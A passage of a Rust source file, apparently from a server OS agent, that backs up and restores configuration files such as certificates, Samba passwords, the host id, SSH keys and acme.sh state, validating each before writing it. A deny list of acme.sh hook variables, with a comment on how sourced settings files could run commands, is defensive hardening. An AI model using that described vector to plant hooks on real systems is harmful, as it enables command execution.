//! The configuration backup's files (see
//! [`zendiloos_agent_proto::ConfigurationPath`]): read whole into a backup,
//! and the restorable ones written back from one. Each is a place of the
//! agent's own; a file is read only if it is a plain file there, never
//! through a link, and no larger than its place allows. acme.sh's files,
//! which its account could swap for links, are reached folder by folder
//! without following one.
//!
//! Samba's password database is put in place with the people's accounts
//! zendiloOS made only: Samba authenticates whoever it names. A copy of it
//! is listed (`pdbedit -L`) beside the place first, and anybody else taken
//! out of the copy (`pdbedit -x`), each said.
//!
//! The host id is written back only on a machine without pools, or if it is
//! this machine's already: a pool imported carries this machine's host id
//! in its labels, and with another one ZFS's units would take it for
//! another machine's at the next boot and leave it out. In the recovery
//! mode no pool is imported; those the next boot imports are in ZFS's cache
//! file, which is there only while it names one.
//!
//! What lies where the agent's sandbox may not write is put back by a unit
//! of its own ([`crate::put_files`]): acme.sh's files as its account, the
//! Backup plugin's key pair as root without capabilities. A project's file
//! goes back with the unit that pins its binds, enabled for the next start,
//! where the project is not deployed here.

use std::fs;
use std::io::{self, Read as _};
use std::os::fd::OwnedFd;
use std::os::unix::fs::{MetadataExt, OpenOptionsExt};
use std::path::{Path, PathBuf};
use std::time::Duration;

use rustix::fs::{Dir, Mode, OFlags, open, openat};
use rustix::io::Errno;
use zendiloos_agent_proto::{
    AcmeAccountFile, AcmeCa, AcmeCertificateFile, AcmeDomain, AcmeEmail, AcmeKey, BACKUP_KEY,
    ConfigurationFile, ConfigurationPath, FileContent, MAX_RESPONSE_BYTES, ProjectName, Response, VmId,
    network_file_name,
};
use zendiloos_exec::{Limits, Program};

use crate::accounts::{AccountFiles, USERS_GROUP};
use crate::etc_units::{EtcFile, EtcUnits};
use crate::operations::OperationError;
use crate::projects::Projects;
use crate::put_files::{PutFile, PutFiles, Writer};
use crate::vms::Vms;
use crate::volume_archive::ManifestKeys;
use crate::web_server::WebServer;

const LIMITS: Limits = Limits { timeout: Duration::from_secs(60), max_stdout: 64 * 1024 };
const SAMBA: &str = "smbd.service";
/// Samba asks the kernel for the network's interfaces as it reads its
/// configuration, and stops if it finds none and is told none: the agent
/// has no network and no netlink. `pdbedit` is told one.
const SAMBA_INTERFACES: &str = "--option=interfaces=127.0.0.1/8";
/// The most a backup's files take in the agent's answer, which may have
/// 16 MiB, base64 a third more: the projects' files are left out beyond it.
const FILES_BUDGET: usize = MAX_RESPONSE_BYTES / 4 * 3 - 512 * 1024;
const FOLDER: OFlags = OFlags::RDONLY.union(OFlags::DIRECTORY).union(OFlags::NOFOLLOW).union(OFlags::CLOEXEC);

/// Where each file of the configuration is; other than the real places in
/// tests. Most are the places of the operations that write them.
#[derive(Debug, Clone)]
pub struct ConfigurationPaths {
    pub own_certificate: PathBuf,
    pub own_key: PathBuf,
    /// `/etc/zendiloos/web/certificates`: `<n>/fullchain.pem`, `<n>/key.pem`.
    pub certificates: PathBuf,
    pub tls_settings: PathBuf,
    pub ssh_settings: PathBuf,
    pub time_servers: PathBuf,
    /// `/var/lib/samba/private/passdb.tdb`.
    pub samba_passwords: PathBuf,
    /// `/etc/hostid`.
    pub host_id: PathBuf,
    /// `/etc/zfs/zpool.cache`.
    pub pool_cache: PathBuf,
    pub id_high_water: PathBuf,
    pub volume_backup_keys: PathBuf,
    /// `/etc/systemd/network`.
    pub network: PathBuf,
    /// The Backup plugin's state, `/var/lib/zendiloos-backup`.
    pub backup: PathBuf,
    /// What acme.sh keeps, `/var/lib/zendiloos-acme`.
    pub acme: PathBuf,
    /// The projects' files, `/etc/zendiloos/projects`.
    pub projects: PathBuf,
    /// The VMs' domains and the records of their devices,
    /// `/etc/zendiloos/vms`.
    pub vm_domains: PathBuf,
}

/// The places of the configuration no operation of its own writes.
#[derive(Debug, Clone)]
pub struct ConfigurationPlaces {
    pub samba_passwords: PathBuf,
    pub host_id: PathBuf,
    /// The pools ZFS's units import at the next boot; only looked at.
    pub pool_cache: PathBuf,
}

impl Default for ConfigurationPlaces {
    fn default() -> Self {
        Self {
            samba_passwords: PathBuf::from("/var/lib/samba/private/passdb.tdb"),
            host_id: PathBuf::from("/etc/hostid"),
            pool_cache: PathBuf::from("/etc/zfs/zpool.cache"),
        }
    }
}

impl ConfigurationPaths {
    fn place(&self, path: &ConfigurationPath) -> PathBuf {
        match path {
            ConfigurationPath::OwnCertificate => self.own_certificate.clone(),
            ConfigurationPath::OwnKey => self.own_key.clone(),
            ConfigurationPath::IssuedCertificate(n) => {
                self.certificates.join(n.to_string()).join("fullchain.pem")
            }
            ConfigurationPath::IssuedKey(n) => self.certificates.join(n.to_string()).join("key.pem"),
            ConfigurationPath::TlsSettings => self.tls_settings.clone(),
            ConfigurationPath::SshSettings => self.ssh_settings.clone(),
            ConfigurationPath::TimeServers => self.time_servers.clone(),
            ConfigurationPath::SambaPasswords => self.samba_passwords.clone(),
            ConfigurationPath::HostId => self.host_id.clone(),
            ConfigurationPath::IdHighWater => self.id_high_water.clone(),
            ConfigurationPath::VolumeBackupKeys => self.volume_backup_keys.clone(),
            ConfigurationPath::Network(name) => self.network.join(name),
            ConfigurationPath::BackupKey => self.backup.join(BACKUP_KEY),
            ConfigurationPath::BackupPublicKey => self.backup.join(format!("{BACKUP_KEY}.pub")),
            ConfigurationPath::AcmeAccount(..) | ConfigurationPath::AcmeCertificate { .. } => path
                .acme_components()
                .unwrap_or_default()
                .iter()
                .fold(self.acme.clone(), |place, part| place.join(part)),
            ConfigurationPath::Project(name) => self.projects.join(format!("{}.json", name.as_str())),
            ConfigurationPath::VmDevices(id) => self.vm_domains.join(format!("{}.devices", id.domain())),
        }
    }
}

#[derive(Debug)]
pub(crate) struct Configuration {
    systemctl: Program,
    zpool: Program,
    pdbedit: Program,
    paths: ConfigurationPaths,
    accounts: AccountFiles,
    /// Held from looking for pools imported until the host id is written:
    /// a pool imported meanwhile would carry this machine's.
    pool_changes: std::sync::Arc<tokio::sync::Mutex<()>>,
    /// The unit the host id, directly in `/etc`, is written in.
    etc: EtcUnits,
    /// The units that put back what lies in `/var`.
    put_files: PutFiles,
}

impl Configuration {
    #[allow(clippy::too_many_arguments)]
    pub(crate) fn new(
        systemctl: Program,
        zpool: Program,
        pdbedit: Program,
        paths: ConfigurationPaths,
        accounts: AccountFiles,
        pool_changes: std::sync::Arc<tokio::sync::Mutex<()>>,
        etc: EtcUnits,
        put_files: PutFiles,
    ) -> Self {
        Self { systemctl, zpool, pdbedit, paths, accounts, pool_changes, etc, put_files }
    }

    /// Every file of the configuration that is there, and the accounts.
    pub(crate) async fn read(
        &self,
        accounts: &crate::accounts::Accounts,
    ) -> Result<Response, OperationError> {
        let (users, groups) = accounts.managed().await?;
        let mut paths = vec![
            ConfigurationPath::OwnCertificate,
            ConfigurationPath::OwnKey,
            ConfigurationPath::TlsSettings,
            ConfigurationPath::SshSettings,
            ConfigurationPath::TimeServers,
            ConfigurationPath::SambaPasswords,
            ConfigurationPath::HostId,
            ConfigurationPath::IdHighWater,
            ConfigurationPath::VolumeBackupKeys,
            ConfigurationPath::BackupKey,
            ConfigurationPath::BackupPublicKey,
        ];
        for number in numbered_folders(&self.paths.certificates)? {
            paths
                .extend([ConfigurationPath::IssuedCertificate(number), ConfigurationPath::IssuedKey(number)]);
        }
        for name in names(&self.paths.network)? {
            if network_file_name(&name) {
                paths.push(ConfigurationPath::Network(name));
            }
        }
        for name in names(&self.paths.vm_domains)? {
            if let Some(id) = name.strip_suffix(".devices").and_then(VmId::of_domain) {
                paths.push(ConfigurationPath::VmDevices(id));
            }
        }
        let mut files = Vec::new();
        for path in paths {
            let place = self.paths.place(&path);
            if let Some(content) = read_plain(&place, path.max_bytes())? {
                files.push(
                    ConfigurationFile::new(path, content)
                        .map_err(|_| OperationError::Refused(format!("{} is too large", place.display())))?,
                );
            }
        }
        files.extend(self.read_acme()?);
        let mut taken: usize = files.iter().map(|file| file.content.as_bytes().len()).sum();
        for name in names(&self.paths.projects)? {
            let Some(project) = name.strip_suffix(".json").and_then(|name| ProjectName::parse(name).ok())
            else {
                continue;
            };
            let path = ConfigurationPath::Project(project);
            let place = self.paths.place(&path);
            match read_limited(&place, path.max_bytes())? {
                Found::Missing => {}
                Found::TooLarge => {
                    tracing::warn!(file = %place.display(), "configuration backup: a project's file is too large to keep; its project is in the database")
                }
                Found::Read(content) if taken + content.len() > FILES_BUDGET => {
                    tracing::warn!(file = %place.display(), "configuration backup: no room for a project's file; its project is in the database")
                }
                Found::Read(content) => {
                    taken += content.len();
                    files.extend(ConfigurationFile::new(path, content).ok());
                }
            }
        }
        Ok(Response::Configuration { files, users, groups })
    }

    /// What acme.sh keeps of each account and certificate that is there,
    /// below its state; a file of it too large is left out, as acme.sh's
    /// account could make one so.
    fn read_acme(&self) -> Result<Vec<ConfigurationFile>, OperationError> {
        let base = &self.paths.acme;
        let mut paths = Vec::new();
        for account in numbered_below(base, &["accounts"])? {
            paths.extend(
                AcmeAccountFile::all().into_iter().map(|file| ConfigurationPath::AcmeAccount(account, file)),
            );
        }
        for certificate in numbered_below(base, &["certificates"])? {
            let number = certificate.to_string();
            for folder in names_below(base, &["certificates", &number])? {
                let (name, ecc) = match folder.strip_suffix("_ecc") {
                    Some(name) => (name, true),
                    None => (folder.as_str(), false),
                };
                let Ok(name) = AcmeDomain::parse(name) else { continue };
                paths.extend(AcmeCertificateFile::ALL.into_iter().map(|file| {
                    ConfigurationPath::AcmeCertificate { certificate, name: name.clone(), ecc, file }
                }));
            }
        }
        let mut files = Vec::new();
        for path in paths {
            let Some(parts) = path.acme_components() else { continue };
            let Some((name, folders)) = parts.split_last() else { continue };
            let folders: Vec<&str> = folders.iter().map(String::as_str).collect();
            let Some(folder) = folder_below(base, &folders)? else { continue };
            match read_at(&folder, name, path.max_bytes(), &self.paths.place(&path))? {
                Found::Missing => {}
                Found::TooLarge => {
                    tracing::warn!(
                        file = path.as_path(),
                        "configuration backup: acme.sh's file is too large to keep"
                    )
                }
                Found::Read(content) => files.extend(ConfigurationFile::new(path, content).ok()),
            }
        }
        Ok(files)
    }

    /// See [`zendiloos_agent_proto::Request::RestoreConfiguration`]. All is
    /// checked before anything is written.
    pub(crate) async fn restore(
        &self,
        files: &[ConfigurationFile],
        web: &WebServer,
        projects: &Projects,
        vms: &Vms,
    ) -> Result<Response, OperationError> {
        for file in files {
            check(file)?;
        }
        let key = files.iter().find(|file| file.path == ConfigurationPath::BackupKey);
        let public = files.iter().find(|file| file.path == ConfigurationPath::BackupPublicKey);
        if key.is_some() != public.is_some() {
            return Err(OperationError::Refused(
                "the Backup plugin's key is put back with its public half".into(),
            ));
        }
        if let (Some(key), Some(public)) = (key, public)
            && !halves_of_one_key(key.content.as_bytes(), public.content.as_bytes())
        {
            return Err(OperationError::Refused(
                "the Backup plugin's key and the public half beside it are not of one key".into(),
            ));
        }
        let mut pinned = Vec::new();
        for file in files {
            if let ConfigurationPath::Project(project) = &file.path {
                pinned.push((project, projects.checked_pins(project, file.content.as_bytes())?));
            }
        }
        let host_id = files.iter().find(|file| file.path == ConfigurationPath::HostId);
        // No pool is imported between the look and the write.
        let _pools = match host_id {
            Some(_) => Some(crate::waiting::lock(&self.pool_changes).await?),
            None => None,
        };
        if let Some(file) = host_id {
            self.check_host_id(file.content.as_bytes()).await?;
        }
        let mut left_out = Vec::new();
        let mut samba_passwords = None;
        if let Some(file) = files.iter().find(|file| file.path == ConfigurationPath::SambaPasswords) {
            let (kept, taken_out) = self.peoples_samba_passwords(file.content.as_bytes()).await?;
            samba_passwords = Some(kept);
            left_out.extend(taken_out);
        }
        let mut pairs = Vec::new();
        for file in files {
            let (place, bytes) = (self.paths.place(&file.path), file.content.as_bytes());
            match file.path {
                ConfigurationPath::OwnCertificate | ConfigurationPath::IssuedCertificate(_) => {
                    pairs.push((place, bytes.to_vec(), 0o644));
                }
                ConfigurationPath::OwnKey | ConfigurationPath::IssuedKey(_) => {
                    pairs.push((place, bytes.to_vec(), 0o600));
                }
                _ => {}
            }
        }
        if !pairs.is_empty() {
            web.put_restored(&pairs).await?;
        }
        for file in files {
            let (place, bytes) = (self.paths.place(&file.path), file.content.as_bytes());
            match file.path {
                ConfigurationPath::SambaPasswords => {
                    let bytes = samba_passwords.as_deref().unwrap_or(bytes);
                    self.put_samba_passwords(&place, bytes).await?;
                }
                ConfigurationPath::HostId => {
                    self.etc.put(&place, EtcFile::File { content: bytes, mode: 0o644 }).await?;
                }
                ConfigurationPath::IdHighWater => {
                    let now = read_plain(&place, file.path.max_bytes())?.unwrap_or_default();
                    let merged =
                        merge_high_water(&String::from_utf8_lossy(&now), &String::from_utf8_lossy(bytes));
                    crate::durable::replace_mode(&place, merged.as_bytes(), 0o644)?;
                }
                // The keys there sign on; the restored ones verify too, so
                // the old machine's backups count as this one's.
                ConfigurationPath::VolumeBackupKeys => {
                    // Checked above: they are keys.
                    let Some(restored) = ManifestKeys::parse(&String::from_utf8_lossy(bytes)) else {
                        continue;
                    };
                    let now = read_plain(&place, file.path.max_bytes())?
                        .and_then(|now| ManifestKeys::parse(&String::from_utf8_lossy(&now)));
                    let merged = match now {
                        Some(now) => now.merged(&restored),
                        None => restored,
                    };
                    crate::durable::replace_mode(&place, merged.text().as_bytes(), 0o600)?;
                }
                _ => {}
            }
        }
        if let (Some(key), Some(public)) = (key, public) {
            let files = [
                put(vec![BACKUP_KEY.to_owned()], 0o600, &key.content),
                put(vec![format!("{BACKUP_KEY}.pub")], 0o644, &public.content),
            ];
            let writer = Writer::StateDirectory { name: "zendiloos-backup" };
            self.put("zendiloos-restore-backup-key.service", &self.paths.backup, writer, &files).await?;
        }
        // acme.sh's settings as checked: only what zendiloOS needs of them.
        let mut acme: Vec<PutFile> = Vec::new();
        for file in files {
            let Some(components) = file.path.acme_components() else { continue };
            if !is_acme_settings_file(&file.path) {
                acme.push(put(components, 0o600, &file.content));
                continue;
            }
            // Checked above, so not refused here.
            match acme_settings(&file.path, file.content.as_bytes()) {
                Ok(Some(kept)) => acme.push(PutFile {
                    path: components,
                    mode: 0o600,
                    content: FileContent::new(kept.into_bytes()),
                }),
                Ok(None) => {}
                Err(why) => {
                    return Err(OperationError::Refused(format!("{}: {why}", file.path.as_path())));
                }
            }
        }
        if !acme.is_empty() {
            let writer = Writer::Account { user: crate::acme::ACME_USER };
            self.put("zendiloos-restore-acme.service", &self.paths.acme, writer, &acme).await?;
        }
        for file in files {
            if let ConfigurationPath::VmDevices(id) = &file.path {
                vms.restore_identity(id, file.content.as_bytes()).await?;
            }
        }
        for (project, pins) in pinned {
            let Some(file) =
                files.iter().find(|file| file.path == ConfigurationPath::Project(project.clone()))
            else {
                continue;
            };
            if !projects.restore(project, file.content.as_bytes(), &pins).await? {
                left_out.push(format!(
                    "the project {} is deployed here: its file and pins stay as they are",
                    project.as_str()
                ));
            }
        }
        tracing::info!(
            files = files.len(),
            left_out = left_out.len(),
            "the configuration's files were restored"
        );
        Ok(if left_out.is_empty() { Response::Done } else { Response::RestoredWithout { left_out } })
    }

    /// Refuses a host id other than this machine's while pools are
    /// imported, or are to be at the next boot (none is in the recovery
    /// mode): they carry this one in their labels.
    async fn check_host_id(&self, restored: &[u8]) -> Result<(), OperationError> {
        let place = &self.paths.host_id;
        if read_plain(place, ConfigurationPath::HostId.max_bytes())?.as_deref() == Some(restored) {
            return Ok(());
        }
        let listed = zendiloos_exec::run(&self.zpool, ["list", "-H", "-o", "name"], LIMITS).await?;
        let listed = listed.success(&self.zpool)?;
        let pools: Vec<String> = String::from_utf8_lossy(&listed.stdout)
            .lines()
            .filter(|line| !line.is_empty())
            .map(str::to_owned)
            .collect();
        let pools = if pools.is_empty() {
            let cache = &self.paths.pool_cache;
            match fs::metadata(cache) {
                Ok(there) if there.len() == 0 => return Ok(()),
                Ok(_) => "this machine has pools it imports at the next boot,".to_owned(),
                Err(e) if e.kind() == io::ErrorKind::NotFound => return Ok(()),
                Err(e) => return Err(OperationError::Read(cache.clone(), e)),
            }
        } else {
            format!("pools are imported here ({})", pools.join(", "))
        };
        Err(OperationError::Refused(format!(
            "{}: kept as it is, as {pools} whose labels carry this machine's: \
             with the backup's, ZFS would take them for another machine's at the next boot and not import \
             them; the backup's pools are imported by force instead",
            ConfigurationPath::HostId.as_path(),
        )))
    }

    /// Samba's password database as restored, with the people's accounts
    /// zendiloOS made only (a managed UID, primary group [`USERS_GROUP`]):
    /// anybody else (root, a system or package account, an app's, one with
    /// no account here) is taken out of a copy beside its place, which is
    /// then listed again; what is left, and a sentence for each taken out.
    /// The copy is removed whatever happens.
    async fn peoples_samba_passwords(
        &self,
        restored: &[u8],
    ) -> Result<(Vec<u8>, Vec<String>), OperationError> {
        let place = &self.paths.samba_passwords;
        let mut copy = place.as_os_str().to_owned();
        copy.push(".zendiloos-check");
        let copy = PathBuf::from(copy);
        if let Some(parent) = place.parent() {
            use std::os::unix::fs::DirBuilderExt;
            fs::DirBuilder::new()
                .recursive(true)
                .mode(0o700)
                .create(parent)
                .map_err(|e| OperationError::Write(parent.to_owned(), e))?;
        }
        crate::durable::replace_mode(&copy, restored, 0o600)?;
        let kept = self.take_out_others(&copy).await;
        let _ = fs::remove_file(&copy);
        kept
    }

    /// [`Configuration::peoples_samba_passwords`] on its copy.
    async fn take_out_others(&self, copy: &Path) -> Result<(Vec<u8>, Vec<String>), OperationError> {
        let place = &self.paths.samba_passwords;
        let refused = |why: String| OperationError::Refused(format!("{}: {why}", place.display()));
        let others = self.others_in(copy).await?;
        let mut taken_out = Vec::new();
        for name in &others {
            let backend = format!("tdbsam:{}", copy.display());
            let user = format!("--user={name}");
            let args = [SAMBA_INTERFACES, "-b", backend.as_str(), "-x", user.as_str()];
            let deleted = zendiloos_exec::run(&self.pdbedit, args, LIMITS).await?;
            if !deleted.status.success() {
                return Err(refused(format!(
                    "{name:?} cannot be taken out of it ({})",
                    deleted.stderr.trim()
                )));
            }
            taken_out.push(format!(
                "Samba's password of {name:?}, who is not one of the people's accounts here: taken out"
            ));
        }
        if !others.is_empty() && !self.others_in(copy).await?.is_empty() {
            return Err(refused("it still names others than the people's accounts".into()));
        }
        let kept = fs::read(copy).map_err(|e| OperationError::Read(copy.to_owned(), e))?;
        Ok((kept, taken_out))
    }

    /// The names a copy of Samba's password database holds that are not
    /// the people's accounts here.
    async fn others_in(&self, copy: &Path) -> Result<Vec<String>, OperationError> {
        let place = &self.paths.samba_passwords;
        let refused = |why: String| OperationError::Refused(format!("{}: {why}", place.display()));
        let backend = format!("tdbsam:{}", copy.display());
        let args = [SAMBA_INTERFACES, "-L", "-b", backend.as_str()];
        let listed = zendiloos_exec::run(&self.pdbedit, args, LIMITS).await?;
        if !listed.status.success() {
            return Err(refused(format!("not a password database Samba reads ({})", listed.stderr.trim())));
        }
        let passwd = fs::read_to_string(&self.accounts.passwd)
            .map_err(|e| OperationError::Read(self.accounts.passwd.clone(), e))?;
        let group = fs::read_to_string(&self.accounts.group)
            .map_err(|e| OperationError::Read(self.accounts.group.clone(), e))?;
        let users_gid = crate::passwd::group_id(&group, USERS_GROUP);
        let mut others = Vec::new();
        // An entry is `name:uid:full name`, the UID -1 for a name with no
        // account; anything else is Samba speaking (a deprecated option).
        for line in String::from_utf8_lossy(&listed.stdout).lines() {
            let mut fields = line.splitn(3, ':');
            let (Some(name), Some(uid)) = (fields.next(), fields.next()) else { continue };
            if uid.trim().parse::<i64>().is_err() || name.is_empty() {
                continue;
            }
            let person = crate::passwd::lookup(&passwd, name).is_some_and(|(uid, gid)| {
                zendiloos_agent_proto::MANAGED_IDS.contains(&uid) && Some(gid) == users_gid
            });
            if !person {
                others.push(name.to_owned());
            }
        }
        Ok(others)
    }

    async fn put(
        &self,
        unit: &str,
        base: &Path,
        writer: Writer<'_>,
        files: &[PutFile],
    ) -> Result<(), OperationError> {
        self.put_files.put(base, unit, writer, files).await
    }

    /// Samba's passwords, with Samba stopped meanwhile (it keeps the
    /// database open) and started again if it ran.
    async fn put_samba_passwords(&self, place: &Path, bytes: &[u8]) -> Result<(), OperationError> {
        let active = zendiloos_exec::run(&self.systemctl, ["is-active", "--quiet", SAMBA], LIMITS)
            .await?
            .status
            .success();
        if active {
            self.systemctl(&["stop", SAMBA]).await?;
        }
        let written = (|| {
            if let Some(parent) = place.parent() {
                use std::os::unix::fs::DirBuilderExt;
                fs::DirBuilder::new()
                    .recursive(true)
                    .mode(0o700)
                    .create(parent)
                    .map_err(|e| OperationError::Write(parent.to_owned(), e))?;
            }
            crate::durable::replace_mode(place, bytes, 0o600)
        })();
        if active {
            self.systemctl(&["start", SAMBA]).await?;
        }
        written
    }

    async fn systemctl(&self, args: &[&str]) -> Result<(), OperationError> {
        zendiloos_exec::run(&self.systemctl, args, LIMITS).await?.success(&self.systemctl)?;
        Ok(())
    }
}

/// Whether `path` is one of acme.sh's settings.
fn is_acme_settings_file(path: &ConfigurationPath) -> bool {
    matches!(
        path,
        ConfigurationPath::AcmeAccount(_, AcmeAccountFile::Settings | AcmeAccountFile::CaSettings(_))
            | ConfigurationPath::AcmeCertificate { file: AcmeCertificateFile::Settings, .. }
    )
}

/// A file for [`crate::put_files`].
fn put(path: Vec<String>, mode: u32, content: &FileContent) -> PutFile {
    PutFile { path, mode, content: content.clone() }
}

fn is_pem(bytes: &[u8]) -> bool {
    std::str::from_utf8(bytes).is_ok_and(|text| text.trim_start().starts_with("-----BEGIN "))
}

/// The Backup plugin's private key as `ssh-keygen` writes it: OpenSSH's,
/// Ed25519, not encrypted.
fn is_openssh_key(bytes: &[u8]) -> bool {
    openssh_ed25519_public(bytes).is_some()
}

/// The public key an OpenSSH private key holds, as `ssh-keygen -y` reads
/// it: its blob (`ssh-ed25519` and the 32 bytes of the key), once every
/// copy of it in the file agrees (before the private part, in it, and as
/// the second half of the private key). `None` for anything else: another
/// type, an encrypted key, more than one.
fn openssh_ed25519_public(bytes: &[u8]) -> Option<Vec<u8>> {
    use base64::Engine as _;
    const BEGIN: &str = "-----BEGIN OPENSSH PRIVATE KEY-----";
    const END: &str = "-----END OPENSSH PRIVATE KEY-----";
    let text = std::str::from_utf8(bytes).ok()?.trim();
    let body = text.strip_prefix(BEGIN)?.strip_suffix(END)?;
    let body: String = body.chars().filter(|c| !c.is_ascii_whitespace()).collect();
    let decoded = base64::engine::general_purpose::STANDARD.decode(body).ok()?;
    let mut key = SshReader(decoded.strip_prefix(b"openssh-key-v1\0")?);
    // Not encrypted: the plugin's key is made without a passphrase.
    if key.string()? != b"none" || key.string()? != b"none" || !key.string()?.is_empty() || key.u32()? != 1 {
        return None;
    }
    let blob = key.string()?.to_vec();
    let mut private = SshReader(key.string()?);
    let mut public = SshReader(&blob);
    let (kind, point) = (public.string()?, public.string()?);
    if kind != b"ssh-ed25519" || point.len() != 32 || !public.0.is_empty() || !key.0.is_empty() {
        return None;
    }
    let (check, again) = (private.u32()?, private.u32()?);
    let (kind, copy, secret) = (private.string()?, private.string()?, private.string()?);
    let agrees = check == again
        && kind == b"ssh-ed25519"
        && copy == point
        && secret.len() == 64
        && secret[32..] == *point;
    agrees.then_some(blob)
}

/// Reads what SSH's wire format holds.
struct SshReader<'a>(&'a [u8]);

impl<'a> SshReader<'a> {
    fn u32(&mut self) -> Option<u32> {
        let (number, rest) = self.0.split_first_chunk::<4>()?;
        self.0 = rest;
        Some(u32::from_be_bytes(*number))
    }

    fn string(&mut self) -> Option<&'a [u8]> {
        let length = usize::try_from(self.u32()?).ok()?;
        if length > self.0.len() {
            return None;
        }
        let (string, rest) = self.0.split_at(length);
        self.0 = rest;
        Some(string)
    }
}

/// Whether `public`, a line `ssh-ed25519 <key> [comment]`, is the public
/// half of the OpenSSH private key `private`.
fn halves_of_one_key(private: &[u8], public: &[u8]) -> bool {
    use base64::Engine as _;
    let Some(blob) = openssh_ed25519_public(private) else { return false };
    let line = std::str::from_utf8(public).unwrap_or_default();
    let line = line.strip_suffix('\n').unwrap_or(line);
    let key = line.split(' ').nth(1).unwrap_or_default();
    base64::engine::general_purpose::STANDARD.decode(key).is_ok_and(|decoded| decoded == blob)
}

/// Its public half, one line: `ssh-ed25519 <key> [comment]`.
fn is_ed25519_line(bytes: &[u8]) -> bool {
    let Ok(text) = std::str::from_utf8(bytes) else { return false };
    let line = text.strip_suffix('\n').unwrap_or(text);
    let mut parts = line.splitn(3, ' ');
    parts.next() == Some("ssh-ed25519")
        && parts.next().is_some_and(|key| {
            !key.is_empty() && key.bytes().all(|b| b.is_ascii_alphanumeric() || b"+/=".contains(&b))
        })
        && parts.next().is_none_or(|comment| comment.bytes().all(|b| (0x20..0x7f).contains(&b)))
}

/// Variables of acme.sh's settings it runs, or copies a certificate to:
/// the hooks of an issue or renewal, the command that reloads a server,
/// the deploy hooks, the files a certificate is installed as, and the hook
/// it notifies with. zendiloOS gives none of them, so acme.sh keeps them
/// empty.
const ACME_COMMANDS: [&str; 10] = [
    "Le_PreHook",
    "Le_PostHook",
    "Le_RenewHook",
    "Le_ReloadCmd",
    "Le_DeployHook",
    "Le_RealCertPath",
    "Le_RealCACertPath",
    "Le_RealKeyPath",
    "Le_RealFullChainPath",
    "NOTIFY_HOOK",
];

/// What a restore writes back of acme.sh's settings at `path`: the
/// variables zendiloOS needs of them, each checked, in the file's order;
/// `None` where it needs none of them. Refused (with why) unless the file
/// is acme.sh's settings as zendiloOS leaves them.
///
/// acme.sh reads them as shell: it sources an account's `account.conf` and
/// its `ca.conf` (`.`), and of a certificate's settings it evaluates each
/// line it looks for. Whatever they assign, it takes as it is, and some of
/// it it runs: the hooks of an issue or renewal and the command that
/// reloads a server (`Le_PreHook`, `Le_ReloadCmd`, …; `_pre_hook` and the
/// like, set as an account's settings are read, take the place of the
/// hooks an issue was given), and other names lead it to further files or
/// programs (`ACCOUNT_CONF_PATH`, `ACME_OPENSSL_BIN`, `USER_PATH`). So a
/// file may hold only comments and plain `NAME='value'` lines, none
/// setting a variable of acme.sh's own (a name beginning with `_`) or one
/// of [`ACME_COMMANDS`] to anything; and of those only these names go
/// back, each with a value of what it is, the others left out (what a DNS
/// provider's script kept, which zendiloOS gives it again at every issue):
/// - an account's `ca.conf`: its URL on the CA's host, the hash of its key
///   and its address, so acme.sh knows the account without asking the CA;
/// - a certificate's settings: its key's length, so a renewal keeps its
///   key;
/// - an account's `account.conf`: nothing, as zendiloOS gives acme.sh all
///   else it needs at every issue.
fn acme_settings(path: &ConfigurationPath, bytes: &[u8]) -> Result<Option<String>, String> {
    let not_settings = || "not acme.sh's settings".to_owned();
    let text = std::str::from_utf8(bytes).map_err(|_| not_settings())?;
    let mut kept = String::new();
    for line in text.lines().map(str::trim) {
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let (name, value) = acme_assignment(line).ok_or_else(not_settings)?;
        if name.starts_with('_') {
            return Err(format!("it sets {name}, a variable of acme.sh's own"));
        }
        if ACME_COMMANDS.contains(&name) && !value.is_empty() {
            return Err(format!("it sets {name}, which acme.sh runs or writes to"));
        }
        let keep = match (path, name) {
            (ConfigurationPath::AcmeAccount(_, AcmeAccountFile::CaSettings(ca)), "ACCOUNT_URL") => {
                Some(is_account_url(*ca, value))
            }
            (ConfigurationPath::AcmeAccount(_, AcmeAccountFile::CaSettings(_)), "CA_KEY_HASH") => Some(
                !value.is_empty()
                    && value.len() <= 128
                    && value.bytes().all(|b| b.is_ascii_alphanumeric() || b"+/=".contains(&b)),
            ),
            (ConfigurationPath::AcmeAccount(_, AcmeAccountFile::CaSettings(_)), "CA_EMAIL") => {
                Some(value.is_empty() || AcmeEmail::parse(value).is_ok())
            }
            (ConfigurationPath::AcmeCertificate { .. }, "Le_Keylength") => Some(
                value.is_empty()
                    || [AcmeKey::Ec256, AcmeKey::Rsa2048, AcmeKey::Rsa4096]
                        .iter()
                        .any(|key| key.keylength() == value),
            ),
            _ => None,
        };
        match keep {
            Some(true) => kept.push_str(&format!("{name}='{value}'\n")),
            Some(false) => return Err(format!("its {name} is not what acme.sh keeps there")),
            None => {}
        }
    }
    Ok((!kept.is_empty()).then_some(kept))
}

/// A line `NAME='value'` as acme.sh writes it (or with a plain value of
/// safe characters): the name and the value, which the shell takes as it
/// is.
fn acme_assignment(line: &str) -> Option<(&str, &str)> {
    let (name, value) = line.split_once('=')?;
    let plain_name = name.bytes().next().is_some_and(|b| b.is_ascii_alphabetic() || b == b'_')
        && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_');
    let value = match value.strip_prefix('\'').and_then(|value| value.strip_suffix('\'')) {
        Some(quoted) if !quoted.contains('\'') => quoted,
        Some(_) => return None,
        None if value.bytes().all(|b| b.is_ascii_alphanumeric() || b"._-:/@,+=".contains(&b)) => value,
        None => return None,
    };
    plain_name.then_some((name, value))
}

/// An account's URL at `ca`, as the CA answers it: on the CA's host.
fn is_account_url(ca: AcmeCa, url: &str) -> bool {
    let [host, _] = ca.folder();
    url.len() <= 512
        && url
            .strip_prefix("https://")
            .and_then(|rest| rest.strip_prefix(host))
            .and_then(|rest| rest.strip_prefix('/'))
            .is_some_and(|path| {
                !path.is_empty() && path.bytes().all(|b| b.is_ascii_alphanumeric() || b"/._-".contains(&b))
            })
}

/// What a restorable file must look like: certificates and keys are PEM,
/// the host id four bytes, the high-water file `uid=`/`gid=` lines, the
/// Backup plugin's keys OpenSSH's, acme.sh's settings plain variables
/// none of which it runs ([`acme_settings`]), a project's file what
/// Compose made of one with pins in its own places.
fn check(file: &ConfigurationFile) -> Result<(), OperationError> {
    let bytes = file.content.as_bytes();
    let refused = |why: &str| Err(OperationError::Refused(format!("{}: {why}", file.path.as_path())));
    match &file.path {
        path if !path.restorable() => refused("not restored from a backup"),
        ConfigurationPath::OwnCertificate
        | ConfigurationPath::IssuedCertificate(_)
        | ConfigurationPath::OwnKey
        | ConfigurationPath::IssuedKey(_)
